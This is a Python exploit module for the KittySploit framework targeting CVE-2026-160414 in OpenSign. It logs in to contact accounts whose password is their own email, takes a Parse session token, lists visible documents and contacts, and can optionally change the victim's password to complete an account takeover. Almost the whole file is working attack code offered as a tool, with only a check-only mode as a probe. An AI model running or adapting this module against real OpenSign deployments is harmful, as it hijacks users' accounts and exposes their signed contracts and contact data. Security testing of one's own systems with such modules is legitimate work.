#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-160414 — OpenSign contact Parse user default password (email as password)."""

from __future__ import annotations

from typing import Any, List, Optional, Tuple

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.protocols.http.parse_rest import Parse_rest

_OPENSIGN_APP_ID = "opensign"
_OPENSIGN_DOCUMENT_CLASS = "contracts_Document"
_OPENSIGN_CONTACT_CLASS = "contracts_Contactbook"


class Module(Auxiliary, Http_client, Parse_rest):
    __info__ = {
        "name": "OpenSign CVE-2026-160414 contact account takeover",
        "description": (
            "OpenSign through 3.3.3 creates a Parse user per contact with email as "
            "username and password. Unauthenticated loginuser (email/email) yields a "
            "Parse session token and contact data; optional password change completes "
            "takeover. Auxiliary: no KittySploit interactive session is registered."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-160414"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-160414",
            "https://github.com/OpenSignLabs/OpenSign",
        ],
        "tags": ["opensign", "parse", "account-takeover", "cve-2026-160414", "auxiliary"],
        "agent": {
            "approval_required": True,
            "reversible": False,
            "produces": ["account_takeover", "session_token"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/opensign_detect",
                    "scanner/http/opensign_cve_2026_160414_detect",
                ],
            },
        },
    }

    parse_application_id = OptString(
        _OPENSIGN_APP_ID,
        "X-Parse-Application-Id",
        required=False,
    )
    contact_email = OptString(
        "",
        "Contact email of the victim Parse user (login = password = email)",
        required=True,
    )
    new_password = OptString(
        "",
        "Change account password after login; omit to only recover the session token",
        required=False,
    )
    check_only = OptBool(
        False,
        "Login probe only: confirm default password, no enumeration or password change",
        required=False,
    )

    def _discover_login(
        self, email: str, password: Optional[str] = None
    ) -> Tuple[Optional[str], int, Any, List[str]]:
        pwd = password if password is not None else email

        def probe(prefix: str):
            return self.parse_cloud_function(
                prefix,
                "loginuser",
                {"email": email, "password": pwd},
            )

        prefix, errors = self.parse_discover_json_mount(probe)
        if not prefix:
            return None, 0, None, errors
        code, data, _ = self.parse_cloud_function(
            prefix, "loginuser", {"email": email, "password": pwd}
        )
        return prefix, code, data, errors

    def _enumerate_contact_session(self, prefix: str, session_token: str) -> dict:
        out: dict = {}
        code, me, _ = self.parse_users_me(prefix, session_token)
        if code == 200 and isinstance(me, dict):
            out["user"] = {
                "name": me.get("name", ""),
                "email": me.get("email", ""),
                "objectId": me.get("objectId", ""),
            }
        code, docs, _ = self.parse_class_query(
            prefix, _OPENSIGN_DOCUMENT_CLASS, session_token
        )
        if code == 200 and isinstance(docs, dict):
            out["documents_visible"] = len(docs.get("results") or [])
        code, contacts, _ = self.parse_class_query(
            prefix, _OPENSIGN_CONTACT_CLASS, session_token
        )
        if code == 200 and isinstance(contacts, dict):
            out["contacts_visible"] = len(contacts.get("results") or [])
        return out

    def run(self):
        email = str(self.contact_email or "").strip()
        if not email:
            print_error("contact_email is required")
            return False

        if bool(self.check_only):
            print_status(f"CVE-2026-160414 login probe — {email}")
        else:
            print_status(f"CVE-2026-160414 contact takeover — {email}")

        prefix, code, data, errors = self._discover_login(email)
        if not prefix:
            detail = "; ".join(errors) if errors else "no Parse API found"
            print_error(detail)
            print_warning("result: inconclusive")
            return False

        print_status(f"Parse API base: {prefix}")
        session_user = self.parse_cloud_function_session(data)

        if not (code == 200 and session_user):
            err = ""
            if isinstance(data, dict):
                err = str(data.get("error") or "")
            print_status(f"login: {err or f'HTTP {code}'}")
            print_warning("result: not vulnerable")
            return False

        token = session_user["sessionToken"]
        user_id = str(session_user.get("objectId") or "")
        print_success(
            "login: accepted email-as-password for %s (%s)"
            % (session_user.get("username", email), user_id)
        )

        if bool(self.check_only):
            self.set_info(
                severity="critical",
                cve="CVE-2026-160414",
                api_prefix=prefix,
                contact_email=email,
                object_id=user_id,
                vulnerable=True,
            )
            print_success("result: vulnerable")
            return True

        summary = self._enumerate_contact_session(prefix, token)
        if summary.get("user"):
            u = summary["user"]
            print_status("users/me: %s (%s)" % (u.get("name", ""), u.get("email", "")))
        if "documents_visible" in summary:
            print_status("documents visible: %d" % summary["documents_visible"])
        if "contacts_visible" in summary:
            print_status("contacts visible: %d" % summary["contacts_visible"])

        new_pwd = str(self.new_password or "").strip()
        password_changed = False
        login_verified = False
        if new_pwd:
            ch_code, _ch, ch_text = self.parse_update_user(
                prefix, user_id, {"password": new_pwd}, token
            )
            password_changed = ch_code == 200
            if password_changed:
                _c, vdata, _ = self.parse_cloud_function(
                    prefix, "loginuser", {"email": email, "password": new_pwd}
                )
                login_verified = _c == 200 and bool(
                    self.parse_cloud_function_session(vdata)
                )
                print_success(
                    "password changed%s"
                    % (
                        " (login verified)"
                        if login_verified
                        else " (login NOT verified)"
                    )
                )
            else:
                print_error(f"password change failed: HTTP {ch_code} {ch_text[:160]}")
                print_status("session token: %s" % token)
        else:
            print_status("session token: %s" % token)

        self.set_info(
            severity="critical",
            cve="CVE-2026-160414",
            api_prefix=prefix,
            contact_email=email,
            object_id=user_id,
            session_token_prefix=token[:24],
            password_changed=password_changed,
            login_verified=login_verified,
            new_password=new_pwd if password_changed else "",
        )
        print_success("result: vulnerable (contact Parse session recovered)")
        return True